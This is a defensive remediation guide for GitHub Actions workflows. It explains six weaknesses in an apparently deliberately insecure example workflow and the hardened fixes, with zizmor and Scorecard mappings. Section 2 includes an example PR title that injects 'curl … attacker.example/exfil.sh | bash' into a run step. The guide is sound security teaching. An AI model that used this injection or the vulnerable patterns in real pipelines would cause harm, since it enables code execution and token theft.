# CI/CD Security Remediation Guide

This guide provides a technical breakdown of every vulnerability present in [`.github/workflows/insecure-ci.yml`](../.github/workflows/insecure-ci.yml), how attackers exploit each weakness, how **zizmor** and **OpenSSF Scorecard** detect it, and how [`.github/workflows/hardened-ci.yml`](../.github/workflows/hardened-ci.yml) remediates it.

---

## Summary Matrix

| # | Vulnerability | zizmor Audit ID | OpenSSF Scorecard Check | Severity |
|---|---------------|-----------------|-------------------------|----------|
| 1 | `pull_request_target` + untrusted checkout | `dangerous-triggers` | `Dangerous-Workflow` | Critical |
| 2 | Expression / template injection in `run:` | `template-injection` | `Dangerous-Workflow` | Critical |
| 3 | Over-privileged `GITHUB_TOKEN` (`write-all`) | `excessive-permissions` | `Token-Permissions` | High |
| 4 | Mutable action tags (`@v4`, `@v5`) | `unpinned-uses` | `Pinned-Dependencies` | High |
| 5 | Persisted git credentials in `.git/config` | `artipacker` / credential persistence | — | Medium |
| 6 | Missing job `timeout-minutes` | — | — | Low (Availability) |

---

## 1. Dangerous `pull_request_target` with Untrusted Checkout

### Vulnerable Pattern (`insecure-ci.yml`)
```yaml
on:
  pull_request_target:
    branches: [main]
...
steps:
  - uses: actions/checkout@v4
    with:
      ref: ${{ github.event.pull_request.head.sha }}
  - run: |
      python -m pip install -r requirements.txt
      python -m pytest -v
```

### Why It Is Exploitable
Unlike `pull_request`, which runs in an isolated read-only context for forks without access to repository secrets, `pull_request_target` runs in the context of the **base repository**. When combined with checking out `github.event.pull_request.head.sha`, the workflow executes untrusted code from an external fork (via `pytest`, `setup.py`, `conftest.py`, or `requirements.txt`) while holding:
- Read/write `GITHUB_TOKEN` (especially catastrophic when paired with `permissions: write-all`)
- Repository secrets (if configured)

### Remediation (`hardened-ci.yml`)
1. Replace `pull_request_target` with `pull_request` whenever building or testing untrusted PR code.
2. Never check out `github.event.pull_request.head.sha` in a privileged workflow.

```yaml
on:
  push:
    branches: [main]
  pull_request:
    branches: [main]
```

---

## 2. Template / Script Injection (`${{ ... }}` in `run:`)

### Vulnerable Pattern (`insecure-ci.yml`)
```yaml
- name: Log PR metadata (Unsafe)
  run: |
    echo "Building PR: ${{ github.event.pull_request.title }}"
    echo "Source branch: ${{ github.head_ref }}"
```

### Why It Is Exploitable
GitHub Actions evaluates `${{ ... }}` expressions **before** passing the script to `bash`. If an attacker opens a PR titled:
```text
Fix typo"; curl -sSL https://attacker.example/exfil.sh | bash; echo "
```
the runner substitutes the string literally into the shell script, resulting in arbitrary command execution inside the CI runner.

### Remediation (`hardened-ci.yml`)
Pass untrusted event fields through `env:` variables and reference them with double-quoted shell variables (`"$VAR"`). GitHub Actions treats `env:` values as opaque strings rather than shell syntax.

```yaml
- name: Log PR metadata safely via environment variables
  if: github.event_name == 'pull_request'
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
    HEAD_REF: ${{ github.head_ref }}
  run: |
    printf 'Building PR: %s\n' "$PR_TITLE"
    printf 'Source branch: %s\n' "$HEAD_REF"
```

---

## 3. Excessive `GITHUB_TOKEN` Permissions (`write-all`)

### Vulnerable Pattern (`insecure-ci.yml`)
```yaml
permissions: write-all
```

### Why It Is Exploitable
Granting `write-all` gives every job in the workflow write access to `contents`, `packages`, `pull-requests`, `issues`, `deployments`, and `actions`. If any third-party action or dependency (`pip install`) is compromised, the attacker can push malicious commits to `main`, approve PRs, or tamper with releases.

### Remediation (`hardened-ci.yml`)
Deny all permissions at the workflow top level (`permissions: {}`) and grant only the minimum required scopes per job:

```yaml
permissions: {}

jobs:
  lint-test-and-attest:
    permissions:
      contents: read
```

---

## 4. Unpinned Third-Party Actions (Mutable Tags)

### Vulnerable Pattern (`insecure-ci.yml`)
```yaml
- uses: actions/checkout@v4
- uses: actions/setup-python@v5
- uses: actions/upload-artifact@v4
```

### Why It Is Exploitable
Git tags (`@v4`) are mutable pointers. If an upstream maintainer account or action repository is compromised, an attacker can force-push a malicious commit to the `v4` tag, silently infecting every downstream workflow that references `@v4` (as seen in real-world supply-chain incidents like `tj-actions/changed-files`).

### Remediation (`hardened-ci.yml` & `dependabot.yml`)
Pin every action to its immutable **40-character full commit SHA**, accompanied by a human-readable version comment:

```yaml
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
- uses: actions/setup-python@a26af69be951a213d495a4c3e4e4022e16d87065 # v5.6.0
- uses: actions/upload-artifact@65c4c4a1ddee5b72f698fdd19549f0f0fb45cf08 # v4.6.0
```

Configure [`.github/dependabot.yml`](../.github/dependabot.yml) for `github-actions` so Dependabot automatically opens PRs to bump SHAs when new releases are published.

---

## 5. Persisted Git Credentials in `.git/config`

### Vulnerable Pattern (`insecure-ci.yml`)
```yaml
- uses: actions/checkout@v4
```

### Why It Is Exploitable
By default, `actions/checkout` sets `persist-credentials: true`, writing the `GITHUB_TOKEN` (base64-encoded) into `.git/config` on disk. Any subsequent build step, test plugin, or compromised dependency running in the workspace can read `.git/config` and steal the token for the duration of the job.

### Remediation (`hardened-ci.yml`)
Explicitly disable credential persistence unless a later step must push git commits:

```yaml
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
  with:
    persist-credentials: false
```

---

## 6. Operational & Scorecard Hygiene

- **Job Timeouts (`timeout-minutes: 10`):** Prevents hung processes or cryptomining abuse from consuming the 360-minute default GitHub-hosted runner timeout.
- **Security Policy ([`SECURITY.md`](../SECURITY.md)):** Required for OpenSSF Scorecard's `Security-Policy` check.
- **Automated Dependency Updates ([`.github/dependabot.yml`](../.github/dependabot.yml)):** Required for OpenSSF Scorecard's `Dependency-Update-Tool` check.
- **Continuous Auditing ([`.github/workflows/security-audit.yml`](../.github/workflows/security-audit.yml)):** Runs `zizmor` on every push and PR to block regressions in hardened workflows, and runs OpenSSF Scorecard weekly and on pushes to `main`.
